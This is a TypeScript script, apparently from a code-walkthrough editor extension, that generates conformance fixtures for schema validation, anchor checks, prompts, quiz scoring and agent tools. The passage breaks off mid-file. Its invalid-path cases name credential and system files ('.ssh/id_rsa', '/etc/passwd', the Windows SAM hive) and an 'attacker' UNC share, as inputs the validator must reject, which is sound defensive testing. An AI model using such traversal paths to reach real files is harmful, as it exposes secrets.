/**
 * 一次性產生 `tests/conformance/` 的一致性 fixture:輸入由下方手寫(萃取自既有
 * Vitest 測試的情境),預期結果由 TS 實作算出——TS 版是規格,Kotlin 版跟著它走
 * (add-jetbrains-player-core design.md 決策 9)。
 *
 * 只在新增 case 時執行;執行後要人工檢查 diff,確認新產生的 expected 合理。
 * 執行方式(在 repo 根目錄):
 * `npx esbuild scripts/gen-conformance-fixtures.ts --bundle --platform=node --outfile=node_modules/.tmp/gen-fixtures.cjs && node node_modules/.tmp/gen-fixtures.cjs`
 */

import { mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { resolveLocale, setLocale } from '../shared/i18n';
import { detectLanguage, EXTENSION_LANGUAGE } from '../shared/language';
import type { AnchorStatus } from '../shared/protocol';
import { resolvePassThreshold, scoreQuiz, validateCodewalk, type CodewalkFile } from '../shared/schema';
import { sanitizeForTerminal, toSingleLine } from '../shared/terminalText';
import { buildAgentWalkList } from '../src/agentWalkList';
import { buildAnchorReport } from '../src/anchorCheck';
import { buildAskAgentPrompt } from '../src/askAgentPrompt';
import { buildCurrentStepSnapshot } from '../src/currentStepSnapshot';
import { computeDiscoveryFileName, normalizeWorkspaceRoot } from '../src/mcpDiscovery';
import { checkWalk, type GitQueries } from '../src/selfCheck';
import { parseOpenUri } from '../src/uriHandler';
import { resolveInWorkspace } from '../src/workspacePath';
import { readSnippetPreviews } from '../src/snippetPreview';

const ROOT = join(process.cwd(), 'tests', 'conformance');

function writeJson(path: string, value: unknown): void {
  mkdirSync(dirname(path), { recursive: true });
  writeFileSync(path, JSON.stringify(value, null, 2) + '\n', 'utf8');
}

function writeText(path: string, value: string): void {
  mkdirSync(dirname(path), { recursive: true });
  writeFileSync(path, value, 'utf8');
}

// ---------------------------------------------------------------- schema

function validSample(): any {
  return {
    title: '範例導讀',
    ref: 'a1b2c3d4',
    steps: [
      {
        title: '第一步',
        file: 'src/index.ts',
        startLine: 1,
        endLine: 1,
        narration: '這是入口檔案',
        terms: [{ term: 'entry point', explanation: '程式進入點' }],
      },
    ],
    quiz: Array.from({ length: 5 }, (_, i) => ({
      question: `題目 ${i + 1}`,
      options: ['A', 'B'],
      correctIndex: 0,
    })),
  };
}

function withStep(patch: Record<string, unknown>): any {
  const s = validSample();
  Object.assign(s.steps[0], patch);
  return s;
}

function withItems(items: unknown[]): any {
  return withStep({ items });
}

function withQuiz0(patch: Record<string, unknown>): any {
  const s = validSample();
  Object.assign(s.quiz[0], patch);
  return s;
}

function validDiff(patch: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    kind: 'diff',
    label: '改了驗證邏輯',
    file: 'src/a.ts',
    startLine: 10,
    endLine: 12,
    oldStartLine: 10,
    diffText: ' const x = 1;\n-const y = 2;\n+const y = 3;',
    ...patch,
  };
}

function without<T extends Record<string, unknown>>(obj: T, key: string): T {
  const copy = { ...obj };
  delete copy[key];
  return copy;
}

/** 以原始 JSON 字串表示的輸入——用於 JS 物件寫不出來的情況(例如 `1.0` 這種帶小數點的整數)。 */
type RawJson = { raw: string };

const schemaCases: Record<string, unknown | RawJson> = {
  // 合法
  'valid-minimal': validSample(),
  'valid-single-line-range': withStep({ startLine: 10, endLine: 10 }),
  'valid-three-questions': { ...validSample(), quiz: validSample().quiz.slice(0, 3) },
  'valid-pass-threshold-in-range': { ...validSample(), passThreshold: 2 },
  'valid-step-anchor': withStep({ anchor: 'export function foo() {}' }),
  'valid-step-anchor-whitespace-only': withStep({ anchor: '   \n  ' }),
  'valid-regenerate-hint-multiline': { ...validSample(), regenerateHint: '第一行\n第二行' },
  'valid-all-item-kinds': withItems([
    { kind: 'tip', text: '可以搭配 X 使用' },
    { kind: 'pitfall', misconception: '這裡是非同步呼叫', reality: '其實是同步阻塞' },
    { kind: 'todo', text: '這段行為未來可能會變' },
    { kind: 'reference', label: 'RFC 793', url: 'https://www.rfc-editor.org/rfc/rfc793' },
    { kind: 'snippet', label: '呼叫端在這裡', file: 'src/caller.ts', startLine: 10, endLine: 20 },
    validDiff(),
  ]),
  'valid-snippet-anchor': withItems([
    { kind: 'snippet', label: 'x', file: 'src/a.ts', startLine: 1, endLine: 2, anchor: 'const x = 1;' },
  ]),
  'valid-diff-only-added': withItems([validDiff({ diffText: '+const x = 1;\n+const y = 2;' })]),
  'valid-diff-only-removed': withItems([validDiff({ diffText: '-const x = 1;\n-const y = 2;' })]),
  'valid-diff-trailing-newline': withItems([validDiff({ diffText: ' context line\n+added line\n' })]),
  'valid-diff-old-start-differs': withItems([validDiff({ startLine: 100, endLine: 102, oldStartLine: 40 })]),
  'valid-option-explanations': withQuiz0({
    optionExplanations: ['錯:混淆了編譯期與執行期', '對:型別在編譯後就消失了'],
  }),
  'valid-path-double-dot-in-name': withStep({ file: 'src/foo..bar.ts' }),
  'valid-path-dot-slash': withStep({ file: './src/index.ts' }),
  'valid-unknown-extra-fields': { ...validSample(), generator: 'hand-written', extra: { nested: [1, 2] } },
  'valid-reference-url-with-port-and-query': withItems([
    { kind: 'reference', label: 'x', url: 'http://localhost:8080/docs?a=1#top' },
  ]),
  'valid-integer-written-as-float': {
    raw: JSON.stringify(validSample()).replace('"startLine":1,"endLine":1', '"startLine":1.0,"endLine":2e0'),
  },

  // 不合法
  'invalid-not-an-object': 'not an object',
  'invalid-null': null,
  'invalid-top-level-array': [],
  'invalid-missing-steps': without(validSample(), 'steps'),
  'invalid-steps-not-array': { ...validSample(), steps: { title: 'x' } },
  'invalid-step-not-object': { ...validSample(), steps: ['x'] },
  'invalid-end-before-start': withStep({ startLine: 20, endLine: 10 }),
  'invalid-line-not-integer': withStep({ startLine: 1.5, endLine: '2' }),
  'invalid-empty-quiz': { ...validSample(), quiz: [] },
  'invalid-correct-index-out-of-range': withQuiz0({ correctIndex: 5 }),
  'invalid-correct-index-negative-and-fraction': (() => {
    const s = validSample();
    s.quiz[0].correctIndex = -1;
    s.quiz[1].correctIndex = 0.5;
    return s;
  })(),
  'invalid-options-too-few': withQuiz0({ options: ['only one'] }),
  'invalid-options-not-array': withQuiz0({ options: 'A,B' }),
  'invalid-pass-threshold-too-large': { ...validSample(), passThreshold: 6 },
  'invalid-pass-threshold-zero': { ...validSample(), passThreshold: 0 },
  'invalid-pass-threshold-fraction': { ...validSample(), passThreshold: 2.5 },
  'invalid-pass-threshold-null': { ...validSample(), passThreshold: null },
  'invalid-step-anchor-number': withStep({ anchor: 123 }),
  'invalid-step-anchor-null': withStep({ anchor: null }),
  'invalid-snippet-anchor-number': withItems([
    { kind: 'snippet', label: 'x', file: 'src/a.ts', startLine: 1, endLine: 2, anchor: 123 },
  ]),
  'invalid-regenerate-hint-empty': { ...validSample(), regenerateHint: '' },
  'invalid-regenerate-hint-whitespace': { ...validSample(), regenerateHint: '   ' },
  'invalid-regenerate-hint-number': { ...validSample(), regenerateHint: 42 },
  'invalid-unknown-item-kind': withItems([{ kind: 'unknown', text: 'x' }]),
  'invalid-item-not-object': withItems([42]),
  'invalid-tip-missing-text': withItems([{ kind: 'tip' }]),
  'invalid-todo-missing-text': withItems([{ kind: 'todo' }]),
  'invalid-pitfall-missing-reality': withItems([{ kind: 'pitfall', misconception: '誤解' }]),
  'invalid-reference-ftp-url': withItems([{ kind: 'reference', label: 'x', url: 'ftp://example.com/file' }]),
  'invalid-reference-malformed-url': withItems([{ kind: 'reference', label: 'x', url: 'not a url' }]),
  'invalid-snippet-missing-file': withItems([{ kind: 'snippet', label: 'x', startLine: 1, endLine: 2 }]),
  'invalid-snippet-end-before-start': withItems([
    { kind: 'snippet', label: 'x', file: 'src/a.ts', startLine: 20, endLine: 10 },
  ]),
  'invalid-items-not-array': withStep({ items: 'not an array' }),
  'invalid-terms-not-array': withStep({ terms: 'x' }),
  'invalid-term-fields': withStep({ terms: [{ term: '', explanation: 3 }, 'x'] }),
  'invalid-diff-missing-label': withItems([without(validDiff(), 'label')]),
  'invalid-diff-missing-diff-text': withItems([without(validDiff(), 'diffText')]),
  'invalid-diff-no-changed-lines': withItems([validDiff({ diffText: ' const x = 1;\n const y = 2;' })]),
  'invalid-diff-missing-old-start-line': withItems([without(validDiff(), 'oldStartLine')]),
  'invalid-diff-old-start-line-zero': withItems([validDiff({ oldStartLine: 0 })]),
  'invalid-option-explanations-not-array': withQuiz0({ optionExplanations: 'not an array' }),
  'invalid-option-explanations-non-string': withQuiz0({ optionExplanations: ['對:...', 123] }),
  'invalid-option-explanations-blank': withQuiz0({ optionExplanations: ['對:...', '   '] }),
  'invalid-option-explanations-too-short': withQuiz0({ optionExplanations: ['只有一個解釋'] }),
  'invalid-option-explanations-too-long': withQuiz0({ optionExplanations: ['一', '二', '三'] }),
  'invalid-path-parent-dir': withStep({ file: '../../../.ssh/id_rsa' }),
  'invalid-path-parent-dir-mid': withStep({ file: 'src/../../../etc/passwd' }),
  'invalid-path-posix-absolute': withStep({ file: '/etc/passwd' }),
  'invalid-path-windows-drive': withStep({ file: 'C:\\Windows\\System32\\config\\SAM' }),
  'invalid-path-windows-unc': withStep({ file: '\\\\attacker\\share\\payload' }),
  'invalid-path-backslash-parent': withStep({ file: '..\\..\\secrets.txt' }),
  'invalid-path-empty': withStep({ file: '' }),
  'invalid-snippet-path-escape': withItems([
    { kind: 'snippet', label: 'x', file: '../outside.ts', startLine: 1, endLine: 2 },
  ]),
  'invalid-many-errors-in-order': {
    title: '  ',
    steps: [{ title: 'x', file: 'a.ts', startLine: 0, endLine: 0 }],
    quiz: [{ question: '', options: [], correctIndex: 'a' }],
    passThreshold: 9,
  },
};

function genSchema(): void {
  for (const [name, input] of Object.entries(schemaCases)) {
    const dir = join(ROOT, 'schema', name);
    let data: unknown;
    if (input !== null && typeof input === 'object' && 'raw' in (input as object)) {
      const raw = (input as RawJson).raw;
      writeText(join(dir, 'walk.json'), raw + '\n');
      data = JSON.parse(raw);
    } else {
      writeJson(join(dir, 'walk.json'), input);
      data = input;
    }
    const result = validateCodewalk(data);
    if (result.valid) {
      writeJson(join(dir, 'expected.json'), { ok: true });
    } else {
      writeJson(join(dir, 'expected.json'), { ok: false, errors: result.errors });
    }
  }
}

// ---------------------------------------------------------------- anchor & snippet-preview

function walkWith(steps: unknown[]): CodewalkFile {
  return {
    title: '範例導讀',
    ref: 'a1b2c3d4',
    steps: steps as CodewalkFile['steps'],
    quiz: [{ question: 'q', options: ['a', 'b'], correctIndex: 0 }],
  };
}

function step(file: string, startLine: number, endLine: number, extra: Record<string, unknown> = {}) {
  return { title: 't', file, startLine, endLine, narration: 'n', ...extra };
}

interface WorkspaceCase {
  files: Record<string, string>;
  walk: CodewalkFile;
}

const anchorCases: Record<string, WorkspaceCase> = {
  'unanchored-no-anchor': {
    files: { 'a.ts': 'a\nb\nc' },
    walk: walkWith([step('a.ts', 1, 2)]),
  },
  'unanchored-whitespace-anchor': {
    files: { 'a.ts': 'a\nb\nc' },
    walk: walkWith([step('a.ts', 1, 2, { anchor: '   \n  ' })]),
  },
  'stale-file-missing': {
    files: {},
    walk: walkWith([step('missing.ts', 1, 2, { anchor: 'a\nb' })]),
  },
  matched: {
    files: { 'a.ts': 'const x = 1;\nconst y = 2;\nconst z = 3;' },
    walk: walkWith([step('a.ts', 1, 2, { anchor: 'const x = 1;\nconst y = 2;' })]),
  },
  'matched-crlf-anchor': {
    files: { 'a.ts': 'const x = 1;\nconst y = 2;' },
    walk: walkWith([step('a.ts', 1, 2, { anchor: 'const x = 1;\r\nconst y = 2;' })]),
  },
  'stale-crlf-file': {
    files: { 'a.ts': 'const x = 1;\r\nconst y = 2;\r\n' },
    walk: walkWith([step('a.ts', 1, 2, { anchor: 'const x = 1;\nconst y = 2;' })]),
  },
  'stale-indentation-changed': {
    files: { 'a.ts': '  const x = 1;\n  const y = 2;' },
    walk: walkWith([step('a.ts', 1, 2, { anchor: 'const x = 1;\nconst y = 2;' })]),
  },
  'shifted-down': {
    files: { 'a.ts': '// new\n// lines\nconst x = 1;\nconst y = 2;\nconst z = 3;' },
    walk: walkWith([step('a.ts', 1, 2, { anchor: 'const x = 1;\nconst y = 2;' })]),
  },
  'shifted-single-line': {
    files: { 'a.ts': 'a\nb\nc\ntarget\nd' },
    walk: walkWith([step('a.ts', 1, 1, { anchor: 'target' })]),
  },
  'stale-not-found': {
    files: { 'a.ts': 'a\nb\nc' },
    walk: walkWith([step('a.ts', 1, 2, { anchor: 'nothing like this' })]),
  },
  'stale-ambiguous': {
    files: { 'a.ts': 'x\ndup\ny\ndup\nz' },
    walk: walkWith([step('a.ts', 1, 1, { anchor: 'dup' })]),
  },
  'stale-mid-line-substring-is-not-a-hit': {
    files: { 'a.ts': 'prefix const x = 1; suffix\nother' },
    walk: walkWith([step('a.ts', 2, 2, { anchor: 'const x = 1;' })]),
  },
  'matched-last-line-without-trailing-newline': {
    files: { 'a.ts': 'a\nb\nlast' },
    walk: walkWith([step('a.ts', 3, 3, { anchor: 'last' })]),
  },
  'matched-range-beyond-file-end': {
    files: { 'a.ts': 'a\nb' },
    walk: walkWith([step('a.ts', 2, 9, { anchor: 'b' })]),
  },
  'report-steps-and-snippets': {
    files: {
      'a.ts': 'one\ntwo\nthree',
      'b.ts': 'moved\nalpha\nbeta',
    },
    walk: walkWith([
      step('a.ts', 1, 1, {
        anchor: 'one',
        items: [
          { kind: 'tip', text: 'not checked' },
          { kind: 'snippet', label: 's', file: 'b.ts', startLine: 1, endLine: 2, anchor: 'alpha\nbeta' },
          { kind: 'snippet', label: 's', file: 'gone.ts', startLine: 1, endLine: 1, anchor: 'x' },
          { kind: 'snippet', label: 's', file: 'a.ts', startLine: 2, endLine: 2 },
          validDiff({ file: 'a.ts' }),
        ],
      }),
      step('b.ts', 1, 1, { anchor: 'not there' }),
      step('a.ts', 3, 3),
    ]),
  },
};

function writeWorkspace(dir: string, c: WorkspaceCase): string {
  const filesDir = join(dir, 'files');
  mkdirSync(filesDir, { recursive: true });
  for (const [name, content] of Object.entries(c.files)) {
    writeText(join(filesDir, name), content);
  }
  // 空目錄進不了 git;放一個 marker,讓「檔案不存在」的 case 仍有工作區目錄可用
  writeText(join(filesDir, '.keep'), '');
  writeJson(join(dir, 'walk.json'), c.walk);
  return filesDir;
}

function genAnchor(): void {
  for (const [name, c] of Object.entries(anchorCases)) {
    const dir = join(ROOT, 'anchor', name);
    const filesDir = writeWorkspace(dir, c);
    writeJson(join(dir, 'expected.json'), buildAnchorReport(filesDir, c.walk));
  }
}

const snippetCases: Record<string, WorkspaceCase> = {
  'file-not-found': {
    files: {},
    walk: walkWith([
      step('a.ts', 1, 1, {
        items: [{ kind: 'snippet', label: 's', file: 'missing.ts', startLine: 1, endLine: 2 }],
      }),
    ]),
  },
  'reads-range-and-language': {
    files: { 'src/Main.java': 'package x;\n\nclass Main {\n  void run() {}\n}\n' },
    walk: walkWith([
      step('src/Main.java', 1, 1, {
        items: [{ kind: 'snippet', label: 's', file: 'src/Main.java', startLine: 3, endLine: 5 }],
      }),
    ]),
  },
  'keeps-item-index-and-skips-non-snippets': {
    files: { 'a.py': 'def f():\n    return 1\n', 'b.unknownext': 'raw text' },
    walk: walkWith([
      step('a.py', 1, 1, {
        items: [
          { kind: 'tip', text: 't' },
          { kind: 'snippet', label: 's', file: 'a.py', startLine: 1, endLine: 2 },
          validDiff({ file: 'a.py' }),
          { kind: 'snippet', label: 's', file: 'b.unknownext', startLine: 1, endLine: 1 },
        ],
      }),
    ]),
  },
  'range-beyond-file-end': {
    files: { 'a.go': 'package main\nfunc main() {}' },
    walk: walkWith([
      step('a.go', 1, 1, {
        items: [{ kind: 'snippet', label: 's', file: 'a.go', startLine: 2, endLine: 50 }],
      }),
    ]),
  },
  'shifted-reads-new-range': {
    files: { 'a.ts': '// added\n// lines\nconst x = 1;\nconst y = 2;' },
    walk: walkWith([
      step('a.ts', 1, 1, {
        items: [
          {
            kind: 'snippet',
            label: 's',
            file: 'a.ts',
            startLine: 1,
            endLine: 2,
            anchor: 'const x = 1;\nconst y = 2;',
          },
        ],
      }),
    ]),
  },
  'stale-returns-anchor-content': {
    files: { 'a.kt': 'fun changed() = 2' },
    walk: walkWith([
      step('a.kt', 1, 1, {
        items: [
          {
            kind: 'snippet',
            label: 's',
            file: 'a.kt',
            startLine: 1,
            endLine: 1,
            anchor: 'fun original() = 1',
          },
        ],
      }),
    ]),
  },
  'stale-file-missing-carries-anchor': {
    files: {},
    walk: walkWith([
      step('a.rs', 1, 1, {
        items: [
          { kind: 'snippet', label: 's', file: 'gone.rs', startLine: 1, endLine: 1, anchor: 'fn main() {}' },
        ],
      }),
    ]),
  },
  'multiple-steps': {
    files: { 'a.ts': 'line1\nline2\nline3' },
    walk: walkWith([
      step('a.ts', 1, 1),
      step('a.ts', 1, 1, {
        items: [{ kind: 'snippet', label: 's', file: 'a.ts', startLine: 2, endLine: 3 }],
      }),
    ]),
  },
};

async function genSnippetPreview(): Promise<void> {
  setLocale('en');
  for (const [name, c] of Object.entries(snippetCases)) {
    const dir = join(ROOT, 'snippet-preview', name);
    const filesDir = writeWorkspace(dir, c);
    const report = buildAnchorReport(filesDir, c.walk);
    // 每個 step 一組預覽結果,對應 controller 切到該 step 時送出的 snippetPreviews
    const perStep = await Promise.all(
      c.walk.steps.map((s, i) => readSnippetPreviews(filesDir, s.items ?? [], report.steps[i].items)),
    );
    writeJson(join(dir, 'expected.json'), perStep);
  }
}

// ---------------------------------------------------------------- ask-agent-prompt

interface PromptInput {
  locale: 'en' | 'zh-tw';
  walkPath: string;
  workspaceRoot?: string;
  stepIndex: number;
  stepStatus: AnchorStatus;
  selection?: string;
}

const promptWalk = walkWith([
  step('src/viewProvider.ts', 45, 52, { title: '為什麼驗證放在這裡' }),
  step('src/Main.java', 10, 12, { title: 'Why validation lives here' }),
]);

const promptCases: Record<string, PromptInput> = {
  'zh-basic': {
    locale: 'zh-tw',
    walkPath: '/repo/.codewalk/2026-08-07-tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 0,
    stepStatus: { kind: 'matched' },
  },
  'en-basic': {
    locale: 'en',
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 1,
    stepStatus: { kind: 'unanchored' },
  },
  'walk-outside-workspace': {
    locale: 'en',
    walkPath: '/elsewhere/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 0,
    stepStatus: { kind: 'matched' },
  },
  'no-workspace-root': {
    locale: 'zh-tw',
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    stepIndex: 0,
    stepStatus: { kind: 'matched' },
  },
  'shifted-uses-new-lines': {
    locale: 'en',
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 0,
    stepStatus: { kind: 'shifted', startLine: 60, endLine: 67 },
  },
  'stale-adds-warning-zh': {
    locale: 'zh-tw',
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 0,
    stepStatus: { kind: 'stale', reason: 'notFound' },
  },
  'stale-adds-warning-en': {
    locale: 'en',
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 1,
    stepStatus: { kind: 'stale', reason: 'fileMissing' },
  },
  'selection-zh': {
    locale: 'zh-tw',
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 0,
    stepStatus: { kind: 'matched' },
    selection: 'tenant 解析\n為什麼在 middleware 之前?',
  },
  'selection-empty-string-en': {
    locale: 'en',
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 1,
    stepStatus: { kind: 'matched' },
    selection: '',
  },
};

function genAskAgentPrompt(): void {
  writeJson(join(ROOT, 'ask-agent-prompt', 'walk.json'), promptWalk);
  for (const [name, input] of Object.entries(promptCases)) {
    const dir = join(ROOT, 'ask-agent-prompt', name);
    writeJson(join(dir, 'input.json'), input);
    setLocale(input.locale);
    writeText(
      join(dir, 'expected.txt'),
      buildAskAgentPrompt({
        walk: promptWalk,
        walkPath: input.walkPath,
        workspaceRoot: input.workspaceRoot,
        stepIndex: input.stepIndex,
        stepStatus: input.stepStatus,
        selection: input.selection,
      }),
    );
  }
  setLocale('en');
}

// ---------------------------------------------------------------- quiz-score

const quizWalk = validSample();
const quizCases: Record<string, { walk: any; answers: number[] }> = {
  'default-majority-pass': { walk: quizWalk, answers: [0, 0, 0, 1, 1] },
  'default-majority-fail': { walk: quizWalk, answers: [0, 0, 1, 1, 1] },
  'custom-threshold': { walk: { ...quizWalk, passThreshold: 4 }, answers: [0, 0, 0, 1, 1] },
  perfect: { walk: quizWalk, answers: [0, 0, 0, 0, 0] },
  'all-wrong': { walk: quizWalk, answers: [1, 1, 1, 1, 1] },
  'unanswered-sentinel': { walk: quizWalk, answers: [0, 0, 0, -1, -1] },
  'fewer-answers-than-questions': { walk: quizWalk, answers: [0, 0] },
  'even-question-count': { walk: { ...quizWalk, quiz: quizWalk.quiz.slice(0, 4) }, answers: [0, 0, 1, 1] },
};

function genQuizScore(): void {
  for (const [name, c] of Object.entries(quizCases)) {
    const dir = join(ROOT, 'quiz-score', name);
    writeJson(join(dir, 'walk.json'), c.walk);
    writeJson(join(dir, 'input.json'), { answers: c.answers });
    writeJson(join(dir, 'expected.json'), {
      threshold: resolvePassThreshold(c.walk),
      ...scoreQuiz(c.walk, c.answers),
    });
  }
}

// ---------------------------------------------------------------- language & locale

function genLanguage(): void {
  const files = [
    ...Object.keys(EXTENSION_LANGUAGE).map((ext) => `src/file.${ext}`),
    'src/Main.JAVA',
    'build.gradle.kts',
    'Makefile',
    '.bashrc',
    'src.v2/Makefile',
    'archive.tar.gz',
    'noext.',
    '',
  ];
  writeJson(
    join(ROOT, 'language', 'cases.json'),
    files.map((file) => ({ file, language: detectLanguage(file) })),
  );
}

function genLocale(): void {
  const inputs: (string | null)[] = [
    'zh-TW',
    'zh-tw',
    'zh-CN',
    'zh',
    'zh-Hant',
    'ZH-HK',
    'en',
    'en-US',
    'ja',
    'de',
    '',
    null,
  ];
  writeJson(
    join(ROOT, 'locale', 'cases.json'),
    inputs.map((input) => ({ input, locale: resolveLocale(input ?? undefined) })),
  );
}

// ---------------------------------------------------------------- selfcheck

/** fixture 描述的假 git 狀態;runner 各自把它包成 `GitQueries`(reading-progress design.md 決策 4)。 */
interface FakeGit {
  isRepo: boolean;
  head: string | null;
  commits: string[];
}

interface SelfCheckCase {
  files: Record<string, string>;
  /** 導讀原文;存成 `walk.txt`,才放得下語法錯誤的 JSON。 */
  walk: string;
  git: FakeGit;
}

/** ref 與 HEAD 一致的乾淨 repo:不是在測 ref 層的 case 都用它,讓 ref 層保持安靜。 */
const CLEAN_GIT: FakeGit = { isRepo: true, head: 'a1b2c3d4', commits: ['a1b2c3d4'] };

function selfCheckCase(files: Record<string, string>, steps: unknown[], git: FakeGit = CLEAN_GIT): SelfCheckCase {
  return { files, walk: JSON.stringify(walkWith(steps), null, 2), git };
}

const ONE_LINE = { 'a.ts': 'const x = 1;\n' };

const selfCheckCases: Record<string, SelfCheckCase> = {
  passed: selfCheckCase(ONE_LINE, [step('a.ts', 1, 1, { anchor: 'const x = 1;' })]),
  'json-syntax': { files: ONE_LINE, walk: '{ "title": "x", ', git: CLEAN_GIT },
  'schema-invalid-multiple': {
    files: ONE_LINE,
    walk: JSON.stringify({ ref: 'a1b2c3d4', steps: [{ title: 't', file: 'a.ts', startLine: 0 }], quiz: [] }),
    git: CLEAN_GIT,
  },
  'file-missing-with-anchor-counts-once': selfCheckCase({}, [step('gone.ts', 1, 1, { anchor: 'x' })]),
  'file-missing-without-anchor': selfCheckCase({}, [step('gone.ts', 1, 1)]),
  'line-out-of-range': selfCheckCase({ 'a.ts': 'a\nb' }, [step('a.ts', 1, 3, { anchor: 'a\nb' })]),
  'trailing-newline-adds-a-line': selfCheckCase({ 'a.ts': 'a\nb\n' }, [step('a.ts', 3, 3)]),
  'anchor-shifted': selfCheckCase({ 'a.ts': '// new\nconst x = 1;\n' }, [step('a.ts', 1, 1, { anchor: 'const x = 1;' })]),
  'anchor-stale-not-found': selfCheckCase(ONE_LINE, [step('a.ts', 1, 1, { anchor: 'nothing like this' })]),
  'anchor-stale-ambiguous': selfCheckCase({ 'a.ts': 'x\ndup\ny\ndup\n' }, [step('a.ts', 1, 1, { anchor: 'dup' })]),
  'anchor-absent': selfCheckCase(ONE_LINE, [step('a.ts', 1, 1)]),
  'diff-item-has-no-anchor-absent': selfCheckCase({ 'a.ts': Array.from({ length: 12 }, (_, i) => `l${i}`).join('\n') }, [
    step('a.ts', 1, 1, { anchor: 'l0', items: [validDiff({ file: 'a.ts' })] }),
  ]),
  'crlf-file': selfCheckCase({ 'a.ts': 'const x = 1;\r\nconst y = 2;\r\n' }, [
    step('a.ts', 1, 2, { anchor: 'const x = 1;\nconst y = 2;' }),
    step('a.ts', 3, 3),
  ]),
  'ref-unknown': selfCheckCase(ONE_LINE, [step('a.ts', 1, 1, { anchor: 'const x = 1;' })], {
    isRepo: true,
    head: 'ffffffff',
    commits: ['ffffffff'],
  }),
  'ref-not-head': selfCheckCase(ONE_LINE, [step('a.ts', 1, 1, { anchor: 'const x = 1;' })], {
    isRepo: true,
    head: 'ffffffff',
    commits: ['ffffffff', 'a1b2c3d4'],
  }),
  'not-a-git-repo-skips-ref': selfCheckCase(ONE_LINE, [step('a.ts', 1, 1, { anchor: 'const x = 1;' })], {
    isRepo: false,
    head: null,
    commits: [],
  }),
};

function fakeGitQueries(git: FakeGit): GitQueries {
  return {
    isRepo: async () => git.isRepo,
    commitExists: async (ref) => git.commits.includes(ref),
    head: async () => git.head,
  };
}

async function genSelfCheck(): Promise<void> {
  for (const [name, c] of Object.entries(selfCheckCases)) {
    const dir = join(ROOT, 'selfcheck', name);
    const filesDir = join(dir, 'files');
    mkdirSync(filesDir, { recursive: true });
    for (const [file, content] of Object.entries(c.files)) {
      writeText(join(filesDir, file), content);
    }
    writeText(join(filesDir, '.keep'), '');
    writeText(join(dir, 'walk.txt'), c.walk);
    writeJson(join(dir, 'git.json'), c.git);
    const result = await checkWalk(join(dir, 'walk.txt'), filesDir, fakeGitQueries(c.git));
    // message 不是合約(措辭隨 parser 與版本而異),walk 只是原樣回傳的輸入路徑
    writeJson(join(dir, 'expected.json'), {
      ok: result.ok,
      summary: result.summary,
      findings: result.findings.map(({ message: _message, ...rest }) => rest),
    });
  }
}

// ---------------------------------------------------------------- agent-tools

/**
 * MCP 工具 `codewalk_current_step`、`codewalk_list_walks` 的回傳形狀:agent 端不分編輯器
 * 用同一套解讀方式(jetbrains-agent-bridge design.md 決策 7)。比對解析後的 JSON 結構。
 */
type AgentToolCase =
  | {
      tool: 'current_step';
      /** false 代表沒有作用中導讀(walk 與 walkPath 皆缺席)。 */
      active: boolean;
      walkPath?: string;
      workspaceRoot?: string;
      stepIndex: number;
      stepStatus: AnchorStatus;
    }
  | { tool: 'list_walks'; workspaceRoot?: string; files: { path: string; title: string }[] };

const agentToolCases: Record<string, AgentToolCase> = {
  'current-step-inactive': { tool: 'current_step', active: false, workspaceRoot: '/repo', stepIndex: 0, stepStatus: { kind: 'unanchored' } },
  'current-step-matched': {
    tool: 'current_step',
    active: true,
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 0,
    stepStatus: { kind: 'matched' },
  },
  'current-step-shifted': {
    tool: 'current_step',
    active: true,
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 1,
    stepStatus: { kind: 'shifted', startLine: 20, endLine: 22 },
  },
  'current-step-stale': {
    tool: 'current_step',
    active: true,
    walkPath: '/repo/.codewalk/tour.codewalk.json',
    workspaceRoot: '/repo',
    stepIndex: 1,
    stepStatus: { kind: 'stale', reason: 'notFound' },
  },
  'current-step-no-workspace': {
    tool: 'current_step',
    active: true,
    walkPath: '/elsewhere/tour.codewalk.json',
    stepIndex: 0,
    stepStatus: { kind: 'unanchored' },
  },
  'list-walks-empty': { tool: 'list_walks', workspaceRoot: '/repo', files: [] },
  'list-walks-multiple': {
    tool: 'list_walks',
    workspaceRoot: '/repo',
    files: [
      { path: '/repo/.codewalk/a.codewalk.json', title: '導讀 A' },
      { path: '/repo/.codewalk/nested/b.codewalk.json', title: 'Walk B' },
    ],
  },
};

function genAgentTools(): void {
  writeJson(join(ROOT, 'agent-tools', 'walk.json'), promptWalk);
  for (const [name, input] of Object.entries(agentToolCases)) {
    const dir = join(ROOT, 'agent-tools', name);
    writeJson(join(dir, 'input.json'), input);
    const expected =
      input.tool === 'current_step'
        ? buildCurrentStepSnapshot({
            walk: input.active ? promptWalk : undefined,
            walkPath: input.active ? input.walkPath : undefined,
            workspaceRoot: input.workspaceRoot,
            stepIndex: input.stepIndex,
            stepStatus: input.stepStatus,
          })
        : buildAgentWalkList(
            input.files.map((f) => ({ path: f.path, title: f.title })),
            input.workspaceRoot,
          );
    writeJson(join(dir, 'expected.json'), expected);
  }
}

// ---------------------------------------------------------------- open-uri & workspace-path

/**
 * `open` URI 的參數解析:VS Code 的 `vscode://…/open?…` 與 JetBrains 的兩個進入點共用同一套規則
 * (jetbrains-agent-bridge design.md 決策 2)。expected 只含兩邊共有的 `walk`、`stepIndex`;
 * JetBrains 額外讀的 `project` 參數在 VS Code 端必須被忽略。
 */
const openUriCases: Record<string, { path: string; query: string }> = {
  'no-step': { path: '/open', query: 'walk=.codewalk/tour.codewalk.json' },
  'step-6': { path: '/open', query: 'walk=.codewalk/tour.codewalk.json&step=6' },
  'step-0': { path: '/open', query: 'walk=tour.codewalk.json&step=0' },
  'step-leading-zero': { path: '/open', query: 'walk=tour.codewalk.json&step=06' },
